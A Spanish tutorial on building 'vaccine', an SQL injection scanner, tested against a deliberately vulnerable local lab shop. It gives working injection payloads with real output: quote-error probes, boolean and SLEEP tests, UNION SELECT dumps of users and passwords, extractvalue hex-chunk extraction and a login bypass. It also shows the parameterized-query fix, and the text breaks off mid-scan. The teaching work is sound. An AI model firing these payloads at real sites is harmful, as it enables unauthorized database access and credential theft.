# vaccine: de un parámetro sospechoso al volcado de la base de datos

Esta guía no parte de la herramienta terminada. Sigue el camino que se recorre
delante de una web desconocida: un formulario o una URL con `?id=1`. Qué se
prueba primero, qué se observa, qué hipótesis sale de ahí y cómo se confirma.
Solo después se convierte ese camino en el programa `vaccine`, pieza a pieza.

Todas las salidas son reales, sacadas del laboratorio del proyecto. Dónde se
lanza cada cosa:

- Todo desde la carpeta `Vaccine/`, con el laboratorio levantado (`make`).
- Las peticiones **a mano** se hacen con `curl` desde el host, contra
  `http://localhost:8000` (el objetivo publicado solo en `127.0.0.1`). Si el
  puerto 8000 ya está ocupado por otro contenedor, `make` falla al publicarlo.
- La herramienta corre **dentro** del contenedor `vaccine_scanner`
  (`docker exec vaccine_scanner vaccine ...` o `make scan-*`), y allí el
  objetivo se llama `http://web:8000`.

Lo que puede cambiar de una máquina a otra: las versiones (`8.0.46` sale de la
imagen `mysql:8.0`, `3.40.1` del SQLite de Debian bookworm), las fechas del
fichero de resultados, los tiempos, y el **orden de las columnas** en MySQL
(se piden a `information_schema` sin `ORDER BY`).

> Solo contra objetivos propios o con permiso. Aquí el objetivo es
> `target/app.py`, una tienda vulnerable a propósito que vive en este repo.

---

## 0. Qué pide el enunciado

Un programa `vaccine` que, dada una URL, lance una batería de pruebas y
detecte **inyección SQL**. Como mínimo:

- `./vaccine [-oX] URL`: `-o` fichero donde guardar los datos (si no se da, uno
  por defecto, creado en la primera ejecución); `-X` método, `GET` por defecto.
  Hay que soportar GET y POST.
- Al menos **2 técnicas** (union, error, boolean, time...) y **2 motores** de
  base de datos (MySQL, SQLite, Oracle, SQL Server...).
- Si es vulnerable: parámetros vulnerables, *payload* usado, nombres de bases,
  tablas y columnas, y un **volcado completo**.
- **Sin librerías que automaticen la inyección** (nada de sqlmap).
- README y una serie de pruebas.

Bonus: más motores, más técnicas, poder cambiar cabeceras como el User-Agent.

**Lo que tenemos.** Una URL (la tienda del laboratorio, sección 1), `curl`,
Python con su biblioteca estándar y un objetivo propio donde probar.

**Lo que todavía no sabemos.** Si algún parámetro llega a una consulta SQL, de
qué motor es, si el valor va como número o como cadena, cuántas columnas tiene
la consulta, qué tablas hay y cómo hacer que la web nos devuelva datos. Es lo
que vamos a ir averiguando.

## 1. El laboratorio

No se puede probar contra webs ajenas, así que el objetivo es propio:

```sh
make            # construye y arranca db, web y scanner
make down       # lo para todo
```

| Contenedor | Qué es |
|---|---|
| `db` | MySQL 8 con una base `shop` |
| `web` | la tienda vulnerable (`target/app.py`), con dos backends: SQLite y MySQL |
| `scanner` | donde corre `vaccine` |

Desde fuera, lo único que vemos es lo que vería un visitante: en
`http://localhost:8000` hay un catálogo con enlaces del tipo
`/sqlite/product?id=1` y `/mysql/product?id=1`, y un formulario de login
(`POST /sqlite/login` y `/mysql/login`). No sabemos qué hay detrás. Esa es la
situación de partida.

Para no leer páginas HTML enteras, una función que se queda con lo que importa
(los productos, el mensaje de error y el resultado del login):

```sh
show() { grep -oE "<div class='product'>[^<]*<b>[^<]*</b>[^<]*</div>|<pre>[^<]*</pre>|<p class='(ok|bad)'>[^<]*</p>"; }
```

Y `curl -G --data-urlencode "id=..."` monta la URL `?id=...` codificando
espacios y comillas, para poder escribir el valor tal cual.

---

## 2. Primer contacto: ¿el parámetro llega a una consulta SQL?

### Paso 1: el comportamiento normal

```
$ curl -s -G --data-urlencode "id=1" http://localhost:8000/sqlite/product | show
<div class='product'>#1 <b>Laptop</b> &mdash; 999.00 &mdash; Fast and light</div>
$ curl -s -G --data-urlencode "id=2" http://localhost:8000/sqlite/product | show
<div class='product'>#2 <b>Keyboard</b> &mdash; 49.90 &mdash; Mechanical, clicky</div>
```

El `id` elige el producto. Lo más probable es que acabe en algo como
`... WHERE id = <lo que mandes>`. Es una hipótesis: hay que forzarla.

### Paso 2: una comilla

La comilla es el carácter que abre y cierra cadenas en SQL. Si la entrada se
pega tal cual dentro de la consulta, una comilla suelta la deja mal formada:

```
$ curl -s -G --data-urlencode "id=1'" http://localhost:8000/sqlite/product | show
<pre>unrecognized token: &quot;&#x27;&quot;</pre>
$ curl -s -o /dev/null -w "%{http_code}\n" -G --data-urlencode "id=1'" http://localhost:8000/sqlite/product
500
```

(La página escapa el HTML: `&quot;` es `"` y `&#x27;` es `'`. El mensaje es
`unrecognized token: "'"`.)

Dos cosas a la vez:

1. **La entrada se concatena en el SQL.** Un `1'` no debería romper nada si se
   tratara como dato; aquí rompe la sintaxis.
2. **El error delata el motor.** `unrecognized token` es el texto de SQLite.

El mismo paso contra el otro backend:

```
$ curl -s -G --data-urlencode "id=1'" http://localhost:8000/mysql/product | show
<pre>(1064, &quot;You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near &#x27;&#x27;&#x27; at line 1&quot;)</pre>
```

`You have an error in your SQL syntax ... MySQL`: es MySQL. Cada motor tiene
sus frases. Esto es la técnica **error-based**: romper la consulta y leer el
error.

### Paso 3: ¿número o cadena?

Si el valor estuviera entre comillas (`WHERE id = '1'`), habría que cerrar la
comilla antes de añadir SQL. Si es un número, se puede añadir directamente:

```
$ curl -s -G --data-urlencode "id=1 OR 1=1" http://localhost:8000/sqlite/product | show
<div class='product'>#1 <b>Laptop</b> &mdash; 999.00 &mdash; Fast and light</div>
<div class='product'>#2 <b>Keyboard</b> &mdash; 49.90 &mdash; Mechanical, clicky</div>
<div class='product'>#3 <b>Monitor</b> &mdash; 199.00 &mdash; 27 inch, 4K</div>
```

`OR 1=1` sin comillas se ejecuta como SQL y la condición pasa a ser siempre
verdadera: salen todos los productos. **Contexto numérico** confirmado.

---

## 3. Confirmar sin depender del error

Muchas webs reales no enseñan el error. Hacen falta pruebas que funcionen
"a ciegas", mirando solo **cómo cambia** la respuesta.

### Boolean-based: una condición verdadera y una falsa

```
$ curl -s -G --data-urlencode "id=1 AND 1=1-- -" http://localhost:8000/sqlite/product | show
<div class='product'>#1 <b>Laptop</b> &mdash; 999.00 &mdash; Fast and light</div>
$ curl -s -G --data-urlencode "id=1 AND 1=2-- -" http://localhost:8000/sqlite/product | show
<p class='bad'>No product found.</p>
```

Si la página **obedece a la condición** (verdadera = la original, falsa =
distinta), lo que escribimos se está evaluando como SQL. El `-- -` es un
comentario: anula lo que la consulta original tuviera detrás de nuestro valor
(aquí no hay nada, pero en el login sí lo habrá). El espacio y el `-` final
son porque MySQL exige un espacio tras `--`.

### Time-based: que la base de datos espere

Si ni el error ni la página cambian, queda el tiempo. MySQL tiene `SLEEP`:

```
$ time curl -s -o /dev/null -G --data-urlencode "id=1" http://localhost:8000/mysql/product

real	0m0.007s
user	0m0.005s
sys	0m0.000s
$ time curl -s -o /dev/null -G --data-urlencode "id=1 AND SLEEP(5)-- -" http://localhost:8000/mysql/product

real	0m5.011s
user	0m0.000s
sys	0m0.008s
```

De milisegundos a 5 segundos: la base de datos ha ejecutado nuestro `SLEEP`.
Es la prueba más ciega (no hace falta ver nada) y la más lenta. SQLite no
tiene `SLEEP`, así que en SQLite esta vía no sirve tal cual.

---

## 4. Sacar datos: UNION

Saber que es inyectable no basta: el enunciado pide bases, tablas, columnas y
volcado. La página **pinta** lo que devuelve la consulta, así que la idea es
añadirle filas nuestras con `UNION SELECT`. Problema: un `UNION` exige el
**mismo número de columnas** que la consulta original, y no lo sabemos.

### Paso 1: contar columnas con `ORDER BY`

`ORDER BY n` ordena por la columna n; si n pasa del número de columnas, error:

```
$ curl -s -G --data-urlencode "id=1 ORDER BY 4-- -" http://localhost:8000/sqlite/product | show
<div class='product'>#1 <b>Laptop</b> &mdash; 999.00 &mdash; Fast and light</div>
$ curl -s -G --data-urlencode "id=1 ORDER BY 5-- -" http://localhost:8000/sqlite/product | show
<pre>1st ORDER BY term out of range - should be between 1 and 4</pre>
$ curl -s -G --data-urlencode "id=1 ORDER BY 5-- -" http://localhost:8000/mysql/product | show
<pre>(1054, &quot;Unknown column &#x27;5&#x27; in &#x27;order clause&#x27;&quot;)</pre>
```

El 4 funciona y el 5 no: **4 columnas**, en los dos motores.

### Paso 2: qué columna se ve

```
$ curl -s -G --data-urlencode "id=-1 UNION SELECT 1,2,3,4-- -" http://localhost:8000/sqlite/product | show
<div class='product'>#1 <b>2</b> &mdash; 3 &mdash; 4</div>
```

`id=-1` no existe, así que la única fila que queda es la nuestra, y los valores
`1`, `2`, `3`, `4` aparecen en la página: las cuatro columnas se reflejan. Basta
con usar la primera para poner ahí lo que queramos leer.

### Paso 3: versión, base de datos, tablas, columnas, filas

Lo que se pide cambia según el motor (cada uno guarda su catálogo en un sitio):

| Qué | MySQL | SQLite |
|---|---|---|
| versión | `@@version` | `sqlite_version()` |
| base actual | `database()` | (siempre `main`) |
| tablas | `information_schema.tables` | `sqlite_master` |
| columnas | `information_schema.columns` | `pragma_table_info('tabla')` |

En MySQL:

```
$ curl -s -G --data-urlencode "id=-1 UNION SELECT @@version,database(),3,4-- -" http://localhost:8000/mysql/product | show
<div class='product'>#8.0.46 <b>shop</b> &mdash; 3 &mdash; 4</div>
$ curl -s -G --data-urlencode "id=-1 UNION SELECT GROUP_CONCAT(table_name),2,3,4 FROM information_schema.tables WHERE table_schema=database()-- -" http://localhost:8000/mysql/product | show
<div class='product'>#products,users <b>2</b> &mdash; 3 &mdash; 4</div>
```

`GROUP_CONCAT` junta muchas filas en una sola celda: así una única columna
reflejada trae la lista entera.

Ahora las columnas de `users`. Primer intento, filtrando solo por nombre de
tabla:

```
$ curl -s -G --data-urlencode "id=-1 UNION SELECT GROUP_CONCAT(column_name),2,3,4 FROM information_schema.columns WHERE table_name=0x7573657273-- -" http://localhost:8000/mysql/product | show
<div class='product'>#CURRENT_CONNECTIONS,MAX_SESSION_CONTROLLED_MEMORY,MAX_SESSION_TOTAL_MEMORY,TOTAL_CONNECTIONS,USER,email,id,password,username <b>2</b> &mdash; 3 &mdash; 4</div>
```

Salen columnas de más: MySQL tiene **otra** tabla `users` (en
`performance_schema`). Por eso la herramienta filtra siempre también por
`table_schema=database()`. Y `0x7573657273` es `'users'` en hexadecimal: MySQL
lo acepta como cadena, y así el *payload* no lleva comillas (que algunas webs
escapan o filtran).

El volcado:

```
$ curl -s -G --data-urlencode "id=-1 UNION SELECT GROUP_CONCAT(username,0x3a,password),2,3,4 FROM users-- -" http://localhost:8000/mysql/product | show
<div class='product'>#admin:S3cr3t_P4ss!,alice:alicepw,bob:bobpw <b>2</b> &mdash; 3 &mdash; 4</div>
```

Lo mismo en SQLite, con su dialecto:

```
$ curl -s -G --data-urlencode "id=-1 UNION SELECT name,2,3,4 FROM sqlite_master-- -" http://localhost:8000/sqlite/product | show
<div class='product'>#products <b>2</b> &mdash; 3 &mdash; 4</div>
<div class='product'>#users <b>2</b> &mdash; 3 &mdash; 4</div>
$ curl -s -G --data-urlencode "id=-1 UNION SELECT GROUP_CONCAT(name),2,3,4 FROM pragma_table_info('users')-- -" http://localhost:8000/sqlite/product | show
<div class='product'>#id,username,password,email <b>2</b> &mdash; 3 &mdash; 4</div>
$ curl -s -G --data-urlencode "id=-1 UNION SELECT GROUP_CONCAT(username||':'||password),2,3,4 FROM users-- -" http://localhost:8000/sqlite/product | show
<div class='product'>#admin:S3cr3t_P4ss!,alice:alicepw,bob:bobpw <b>2</b> &mdash; 3 &mdash; 4</div>
```

### Plan B sin UNION: el dato dentro del error (MySQL)

Si la página no pinta filas pero sí enseña errores, MySQL tiene un truco:
`extractvalue` da un error de XPath que **incluye** el texto que le pases.

```
$ curl -s -G --data-urlencode "id=1 AND extractvalue(1,concat(0x7e,(SELECT @@version)))-- -" http://localhost:8000/mysql/product | show
<pre>(1105, &quot;XPATH syntax error: &#x27;~8.0.46&#x27;&quot;)</pre>
```

Funciona, pero tiene dos problemas. El primero: el mensaje se corta a 32
caracteres.

```
$ curl -s -G --data-urlencode "id=1 AND extractvalue(1,concat(0x7e,(SELECT GROUP_CONCAT(username,0x3a,password) FROM users)))-- -" http://localhost:8000/mysql/product | show
<pre>(1105, &quot;XPATH syntax error: &#x27;~admin:S3cr3t_P4ss!,alice:alicep&#x27;&quot;)</pre>
```

El segundo: esta web no enseña el texto del error tal cual. Un salto de línea
(el separador natural de una lista) llega como los dos caracteres `\n`:

```
$ curl -s -G --data-urlencode "id=1 AND extractvalue(1,concat(0x7e,(SELECT GROUP_CONCAT(table_name SEPARATOR 0x0a) FROM information_schema.tables WHERE table_schema=database())))-- -" http://localhost:8000/mysql/product | show
<pre>(1105, &quot;XPATH syntax error: &#x27;~products\nusers&#x27;&quot;)</pre>
```

¿`products\nusers` es un salto de línea o una tabla con una barra en el
nombre? Desde fuera no se sabe. Las dos cosas se resuelven igual: pedir el
valor **en hexadecimal** (`HEX()`: solo `0-9A-F`, nada que la web pueda
escapar) y **a trozos** (`MID(texto, desde, cuántos)`), 24 dígitos cada vez para
no pasar de 32 con el `~`:

```
$ curl -s -G --data-urlencode "id=1 AND extractvalue(1,concat(0x7e,(SELECT MID(HEX(GROUP_CONCAT(username,0x3a,password)),1,24) FROM users)))-- -" http://localhost:8000/mysql/product | show
<pre>(1105, &quot;XPATH syntax error: &#x27;~61646D696E3A533363723374&#x27;&quot;)</pre>
$ curl -s -G --data-urlencode "id=1 AND extractvalue(1,concat(0x7e,(SELECT MID(HEX(GROUP_CONCAT(username,0x3a,password)),25,24) FROM users)))-- -" http://localhost:8000/mysql/product | show
<pre>(1105, &quot;XPATH syntax error: &#x27;~5F50347373212C616C696365&#x27;&quot;)</pre>
$ curl -s -G --data-urlencode "id=1 AND extractvalue(1,concat(0x7e,(SELECT MID(HEX(GROUP_CONCAT(username,0x3a,password)),49,24) FROM users)))-- -" http://localhost:8000/mysql/product | show
<pre>(1105, &quot;XPATH syntax error: &#x27;~3A616C69636570772C626F62&#x27;&quot;)</pre>
$ curl -s -G --data-urlencode "id=1 AND extractvalue(1,concat(0x7e,(SELECT MID(HEX(GROUP_CONCAT(username,0x3a,password)),73,24) FROM users)))-- -" http://localhost:8000/mysql/product | show
<pre>(1105, &quot;XPATH syntax error: &#x27;~3A626F627077&#x27;&quot;)</pre>
$ echo 61646D696E3A5333637233745F50347373212C616C6963653A616C69636570772C626F623A626F627077 | xxd -r -p; echo
admin:S3cr3t_P4ss!,alice:alicepw,bob:bobpw
```

El último trozo trae menos de 24 dígitos: ahí se acaba el valor. Juntando los
trozos y deshaciendo el hexadecimal sale el texto entero, sin cortes ni
escapes. Funciona, pero cuesta una petición por cada 12 caracteres: por eso es
plan B. Con UNION se lee todo de una vez.

---

## 5. El login: contexto de cadena

El formulario de login manda `username` y `password` por POST. Lo mismo de
antes, ahora en el cuerpo de la petición (`curl --data-urlencode` sin `-G`):

```
$ curl -s --data-urlencode "username=admin" --data-urlencode "password=x" http://localhost:8000/sqlite/login | show
<p class='bad'>Invalid credentials.</p>
$ curl -s --data-urlencode "username=admin" --data-urlencode "password=x'" http://localhost:8000/sqlite/login | show
<pre>unrecognized token: &quot;&#x27;x&#x27;&#x27;&quot;</pre>
```

El error enseña el trozo `'x''`: nuestro valor está **entre comillas**. Para
inyectar hay que cerrar esa comilla y luego encajar o comentar la que sobra:

```
$ curl -s --data-urlencode "username=admin" --data-urlencode "password=' OR '1'='1" http://localhost:8000/sqlite/login | show
<p class='ok'>Logged in as admin.</p>
$ curl -s --data-urlencode "username=admin" --data-urlencode "password=x' OR '1'='2'-- -" http://localhost:8000/sqlite/login | show
<p class='bad'>Invalid credentials.</p>
```

El primero es el *bypass* clásico de login: la condición queda
`... AND password = '' OR '1'='1'`, siempre verdadera. El segundo es su
versión falsa: la respuesta obedece a la condición.

¿Y extraer datos? La página escribe el nombre del usuario que devuelve la
consulta. Con `ORDER BY` igual que antes salen 2 columnas, y la segunda es la
que se pinta:

```
$ curl -s --data-urlencode "username=admin" --data-urlencode "password=x' UNION SELECT 1,'qZx'-- -" http://localhost:8000/sqlite/login | show
<p class='ok'>Logged in as qZx.</p>
$ curl -s --data-urlencode "username=admin" --data-urlencode "password=x' UNION SELECT 1,password FROM users WHERE username='admin'-- -" http://localhost:8000/sqlite/login | show
<p class='ok'>Logged in as S3cr3t_P4ss!.</p>
```

Un detalle que luego importa: la página solo pinta **la primera fila**. Por el
parámetro `password` la condición original no devuelve nada (contraseña `x`
mala) y la primera fila es la nuestra. Por `username=admin` la primera fila es
la del admin real, y la nuestra no se ve.

---

## 6. Paréntesis: mirar las soluciones (el código del objetivo)

No es un paso del camino, solo una confirmación. Todo lo anterior se dedujo
desde fuera; el código (`target/app.py`) lo confirma:

```python
sql = (f"SELECT id, name, price, description "
       f"FROM products WHERE id = {pid}")                 # numérico, 4 columnas
...
sql = (f"SELECT id, username FROM users "
       f"WHERE username = '{user}' AND password = '{pw}'")  # cadena, 2 columnas
...
except Exception as e:                 # VULNERABLE: the error is echoed
    ... f"<pre>{html.escape(str(e))}</pre>"
```

Dos fallos: **concatenar** la entrada en el SQL y **enseñar el error**. Lo
correcto son consultas parametrizadas (`WHERE id = ?`, el valor va aparte y
nunca se interpreta como SQL) y un mensaje genérico de error.

---

## 7. Automatizarlo: `vaccine`

Problema: los pasos de las secciones 2 a 5 funcionan, pero repetirlos a mano en
cada parámetro de cada URL es lento y propenso a errores. Queremos un programa
que los haga solo, sin saber de antemano el motor ni el contexto. Restricción
del enunciado: solo biblioteca estándar de Python (`urllib`, `re`, `difflib`);
cada *payload* es una cadena construida a mano.

Lo vamos construyendo pieza a pieza y midiendo cada una contra el laboratorio.
Para enseñar los fallos de verdad, usamos dos versiones del programa: la actual
(`/usr/local/bin/vaccine` en el contenedor) y la anterior, la del commit
`2d36454` del repo, que copiamos al contenedor como `/tmp/vaccine_old`:

```
$ git show 2d36454:Vaccine/vaccine > vaccine_old
$ docker cp vaccine_old vaccine_scanner:/tmp/vaccine_old
```

(Esa versión anterior todavía tenía los cuatro problemas que salen en los pasos
7.3 a 7.6; son los que se arreglaron.)

### 7.1 Primera pieza: la comilla y las firmas de error

Pregunta: ¿cómo automatizamos el paso 2 de la sección 2? A mano mandábamos `1'`
y mirábamos si salía un error de base de datos. Es lo mismo: añadir `'` al
valor y buscar en la respuesta una **firma** (un texto que solo sale en el
error de un motor concreto, como `unrecognized token` en SQLite o
`You have an error in your SQL syntax ... MySQL`). Si hay firma, el parámetro
es inyectable **y** sabemos el motor.

No tenemos el programa en ese estado mínimo, así que aislamos la pieza: la
función de error-based del programa actual, llamada sola contra el producto:

```
$ docker exec -i vaccine_scanner python3 - <<'EOF'
import importlib.machinery
v = importlib.machinery.SourceFileLoader("v", "/usr/local/bin/vaccine").load_module()
s = v.Scanner(v.Http("GET", {"User-Agent": "x"}), "http://web:8000/sqlite/product", [("id", "1")], "query", None)
f = v.Finding("id")
print(s.detect_error(f, "1"), f.engine, f.techniques)
EOF
True SQLite [('error-based', "id=1'", None)]
```

Una comilla basta y sale el motor. Pero el programa no prueba solo `'`: prueba
una lista de sufijos (`'`, `"`, `')`, `';`, `"))` y `` ` ``). ¿Por qué? Porque
la comilla que rompe la consulta depende de cómo la web monte el SQL, y
podemos comprobarlo. Probando los seis sufijos contra el login de SQLite por
`username` (el valor va entre comillas simples, sección 5):

```
/sqlite/login    username  "'"    500 SQLite
/sqlite/login    username  '"'    200 None
/sqlite/login    username  "')"   500 None
/sqlite/login    username  "';"   500 None
/sqlite/login    username  '"))'  200 None
/sqlite/login    username  '`'    200 None
```

(Columnas: ruta, parámetro, sufijo, código HTTP y motor reconocido.) Tres
cosas se ven:

- `"` y `` ` `` dan 200: dentro de una cadena entre comillas simples una comilla
  doble es un carácter inofensivo. El sufijo útil depende del contexto.
- En `sqlite/product` y en `mysql/product` los seis sufijos dan 500 con
  firma, y en `mysql/login` también `'`, `')` y `';`. Es decir, en este
  laboratorio la primera, `'`, ya bastaba siempre.
- `')` y `';` dan 500 en el login de SQLite pero **sin motor reconocido**: el
  mensaje es `near ")": syntax error` y la página lo escapa como
  `near &quot;)&quot;`, así que la firma, que busca las comillas literales, no
  casa. No importa aquí porque `'` ya detecta, pero es una firma que no sirve
  contra una página que escape el HTML.

Decisión: los sufijos se prueban en orden y se para en el primero que da una
firma. `'` va primero porque es el que abrió todos los casos del laboratorio;
el resto son respaldo para webs donde el valor va entre comillas dobles o
entre paréntesis (aquí nunca hacen falta). Cómo lo verificamos: la salida
anterior (`True SQLite`) y, más adelante, el escaneo completo.

### 7.2 Segunda pieza: booleana, UNION y extracción. El producto sale bien

Problema: el error solo da el motor, y el enunciado pide tablas, columnas y
volcado. Añadimos tres cosas, cada una copia de lo que hicimos a mano.

**Booleana (sección 3).** Mandamos la pareja verdadera/falsa (`AND 1=1-- -` y
`AND 1=2-- -`) y comprobamos que las dos páginas son distintas. Decidir "son
distintas" de forma automática no es trivial, así que la primera idea es la más
simple: normalizar las páginas (fuera números y espacios repetidos, por si la
página repite el *payload* con su `1=1`/`1=2`) y exigir que se parezcan menos
del 95 % con `difflib.SequenceMatcher`. Medimos en el producto:

```
$ docker exec -i vaccine_scanner python3 - <<'EOF'
import importlib.machinery, urllib.parse, urllib.request, urllib.error
v = importlib.machinery.SourceFileLoader("v", "/usr/local/bin/vaccine").load_module()
def get(url, data=None):
    try:
        return v.normalize(urllib.request.urlopen(url, data).read().decode())
    except urllib.error.HTTPError as e:
        return v.normalize(e.read().decode())
def prod(c):
    return get("http://web:8000/sqlite/product?" + urllib.parse.urlencode({"id": c}))
t, f = prod("1 AND 1=1-- -"), prod("1 AND 1=2-- -")
print(round(v.similar(t, f), 3))
print(t == f)
EOF
0.935
False
```

Un 93,5 % de parecido está por debajo del 95 %: se consideran distintas, y
acertamos (un producto frente a "No product found"). Ojo: está bastante cerca
del umbral. Lo recordamos para el paso 7.3.

**UNION (sección 4).** Hacemos lo mismo que a mano: `ORDER BY 1`, `2`, ...
hasta que la consulta falla o la página cambia; el último que funcionó es el
número de columnas. Luego `UNION SELECT` con un marcador distinto por columna
(`'qZx0qZx','qZx1qZx',...`) y miramos cuál aparece en la página. Dos fallos
que hay que cubrir, y los dos los hemos visto con salida real:

- Un parámetro que no llega al SQL (`?foo=1`) no hace fallar nunca al
  `ORDER BY`: la página es siempre la misma. Sin freno, el bucle seguiría
  eternamente creyendo que hay un número enorme de columnas. Por eso el bucle
  para en 15 y, si llega al tope sin fallar, **descarta** el resultado:

  ```
  foo, ORDER BY count: 0
  ```

  (Es el valor que devuelve la pieza de conteo con `foo`: 0 columnas, nada que
  explotar. La petición `1 ORDER BY 15-- -` devuelve 200 con la misma página.)
- Un `UNION` mal montado puede dar error y el error **repetir la consulta**,
  con nuestros marcadores dentro. En MySQL, probando el contexto de cadena
  (`1'`) sobre un id numérico:

  ```
  500 True
  <pre>(1064, "You have an error in your SQL syntax; ... near '' UNION SELECT 'qZx0qZx','qZx1qZx','qZx2qZx','qZx3qZx'-- -' at line 1")</pre>
  (None, 'MySQL', "1' UNION SELECT 'qZx0qZx',...")
  ```

  `500 True` es el código y que `qZx0qZx` aparece en la página; pero eso no es
  un reflejo, es el error citando nuestra entrada. Por eso, si la respuesta
  tiene una firma de error, la pieza devuelve "ninguna columna reflejada"
  (el `None` de la última línea).

**Extracción.** Saber las columnas y cuál se pinta no basta: hace falta una
función que dado un trozo de SQL devuelva el texto que produce, para pedir con
ella versión, base, tablas, columnas y filas (lo que hicimos a mano con
`GROUP_CONCAT` en la sección 4). Problema: la respuesta es una página llena de
HTML, ¿cómo encontramos el dato? Lo envolvemos en un centinela, `VxV`, y lo
recortamos con una expresión regular. Lo vemos con una petición real de la
versión en SQLite:

```
-> id = -1 UNION SELECT 'VxV'||(SELECT sqlite_version())||'VxV',NULL,NULL,NULL-- -
<- ["<div class='product'>#VxV3.40.1VxV <b>None</b> &mdash; None &mdash; None</div>"]
3.40.1
```

El centinela aparece delimitando el valor y la expresión regular se queda con
`3.40.1`. Las columnas que no se pintan van a `NULL`. Las diferencias entre
motores (la tabla de la sección 4) se reducen a qué SQL se pide: en MySQL las
cadenas van en hexadecimal (`0x...`, sin comillas); en SQLite van entre
comillas, porque SQLite no lee `0x...` como cadena. Para las filas se junta
todo con `GROUP_CONCAT` (columnas separadas por tabulador, filas por salto de
línea).

**Temporal (sección 3), solo MySQL.** Si ni el error ni la página dijeran
nada, quedaría el tiempo: `valor AND SLEEP(5)-- -`. Se marca si la respuesta
tarda 4 s o más y la original no. SQLite no tiene `SLEEP` (lo vimos en la
sección 3), así que solo se prueba contra MySQL.

Cómo lo verificamos: escaneamos los dos productos y comparamos con lo que
sacamos a mano en la sección 4.

```
$ make scan-sqlite
docker exec vaccine_scanner vaccine "http://web:8000/sqlite/product?id=1"
vaccine 1.0: testing GET http://web:8000/sqlite/product
  parameters: id

[*] testing parameter: 'id'
    [+] error-based: id=1'
    [+] boolean-based blind: id=1 AND 1=1-- -
    [+] UNION-based: id=-1 UNION SELECT 'qZx0qZx','qZx1qZx','qZx2qZx','qZx3qZx'-- -  (4 columns, reflected at position 1)
    [+] engine: SQLite
    [+] version: 3.40.1
    [+] database: main
    [+] tables: products, users
    [+] products (id, name, price, description): 3 row(s)
          1 | Laptop | 999.00 | Fast and light
          2 | Keyboard | 49.90 | Mechanical, clicky
          3 | Monitor | 199.00 | 27 inch, 4K
    [+] users (id, username, password, email): 3 row(s)
          1 | admin | S3cr3t_P4ss! | admin@shop.local
          2 | alice | alicepw | alice@shop.local
          3 | bob | bobpw | bob@shop.local

[!] VULNERABLE  (results saved to vaccine_results.json)
$ make scan-mysql
docker exec vaccine_scanner vaccine "http://web:8000/mysql/product?id=1"
vaccine 1.0: testing GET http://web:8000/mysql/product
  parameters: id

[*] testing parameter: 'id'
    [+] error-based: id=1'
    [+] boolean-based blind: id=1 AND 1=1-- -
    [+] UNION-based: id=-1 UNION SELECT 'qZx0qZx','qZx1qZx','qZx2qZx','qZx3qZx'-- -  (4 columns, reflected at position 1)
    [+] time-based blind: id=1 AND SLEEP(5)-- -
    [+] engine: MySQL
    [+] version: 8.0.46
    [+] database: shop
    [+] tables: products, users
    [+] products (description, id, name, price): 3 row(s)
          Fast and light | 1 | Laptop | 999.00
          Mechanical, clicky | 2 | Keyboard | 49.90
          27 inch, 4K | 3 | Monitor | 199.00
    [+] users (email, id, password, username): 3 row(s)
          admin@shop.local | 1 | S3cr3t_P4ss! | admin
          alice@shop.local | 2 | alicepw | alice
          bob@shop.local | 3 | bobpw | bob

[!] VULNERABLE  (results saved to vaccine_results.json)
```

Mismos datos que a mano: versión, base, las dos tablas y el volcado con la
contraseña del admin. (En MySQL el orden de las columnas es el de
`information_schema`, que aquí salió alfabético, y puede variar de una
máquina a otra.) El producto sale bien con una regla de similitud al 95 %. Hasta
aquí todo bien; falta el login.

### 7.3 El login: la booleana no sale

Problema: el login es POST. Con `-X POST --data "username=admin&password=x"` los
parámetros a probar salen del cuerpo y se mandan en el cuerpo (`urlencode`); las
cookies se conservan entre peticiones con un `CookieJar`. Escaneamos el login
de SQLite con la versión anterior:

```
$ docker exec vaccine_scanner /tmp/vaccine_old -X POST --data "username=admin&password=x" -o /tmp/old1.json "http://web:8000/sqlite/login" | head -n 14
vaccine 1.0: testing POST http://web:8000/sqlite/login
  parameters: username, password

[*] testing parameter: 'username'
    [+] error-based: username=admin'
    [+] engine: SQLite

[*] testing parameter: 'password'
    [+] error-based: password=x'
    [+] UNION-based: 2 columns, reflected at position 2
    [+] engine: SQLite
    [+] version: 3.40.1
    [+] database: main
    [+] tables: products, users
```

Falta algo: por `password` sale error y UNION, pero **no la booleana**, y a
mano (sección 5) era evidente: `' OR '1'='1` entra, `x' OR '1'='2'-- -` no.
Hipótesis: la regla "se parecen menos del 95 %" no es buena para esta página.
Medimos las dos respuestas del login, igual que hicimos con el producto:

```
$ docker exec -i vaccine_scanner python3 - <<'EOF'
import importlib.machinery, urllib.parse, urllib.request, urllib.error
v = importlib.machinery.SourceFileLoader("v", "/usr/local/bin/vaccine").load_module()
def post(pw):
    data = urllib.parse.urlencode([("username", "admin"), ("password", pw)]).encode()
    try:
        return v.normalize(urllib.request.urlopen("http://web:8000/sqlite/login", data).read().decode())
    except urllib.error.HTTPError as e:
        return v.normalize(e.read().decode())
t, f = post("x' OR '1'='1'-- -"), post("x' OR '1'='2'-- -")
print(round(v.similar(t, f), 3))
print(t == f)
EOF
0.972
False
```

"Logged in as admin" frente a "Invalid credentials" son cuatro palabras en una
página grande: un **97,2 %** de parecido, por encima del 95 %, así que la regla
las daba por iguales. Y el producto, con un 93,5 %, estaba a solo dos puntos
del umbral. Bajar el umbral no arregla nada: cualquier número fijo falla con
una página aún más grande, o da falsos positivos con una que cambie un poco
sola.

Nota: la salida muestra también `False` en la segunda línea: las dos páginas, ya
normalizadas, **no son iguales**. Eso es lo que sí es fiable. La pregunta buena
no es "¿cuánto se parecen?" sino "¿son distintas, y lo son *por la
condición*?". Decisión, con sus motivos:

- verdadera y falsa (normalizadas) **no son iguales**: no hay umbral que ajustar;
- ninguna es un error (si lo fuera, la diferencia sería por romper la
  consulta, no por la condición);
- **una** de las dos se parece más del 95 % a la página original. Con `AND`, la
  original es la "verdadera"; con `OR` en un login, la original (contraseña
  mala) es la "falsa". Así valen las dos formas;
- y se **repiten** las dos peticiones: tienen que salir otra vez las mismas
  dos páginas. Si la web cambia sola (un token, un anuncio), la repetición no
  coincide y no se marca nada: así lo estricto de "no son iguales" no se
  convierte en falsos positivos.

Cómo lo verificamos: el mismo escaneo con la versión actual, y un parámetro que
no llega al SQL, que no debe salir marcado:

```
$ make scan-login
docker exec vaccine_scanner vaccine -X POST \
		--data "username=admin&password=x" "http://web:8000/sqlite/login"
vaccine 1.0: testing POST http://web:8000/sqlite/login
  parameters: username, password

[*] testing parameter: 'username'
    [+] error-based: username=admin'
    [+] engine: SQLite

[*] testing parameter: 'password'
    [+] error-based: password=x'
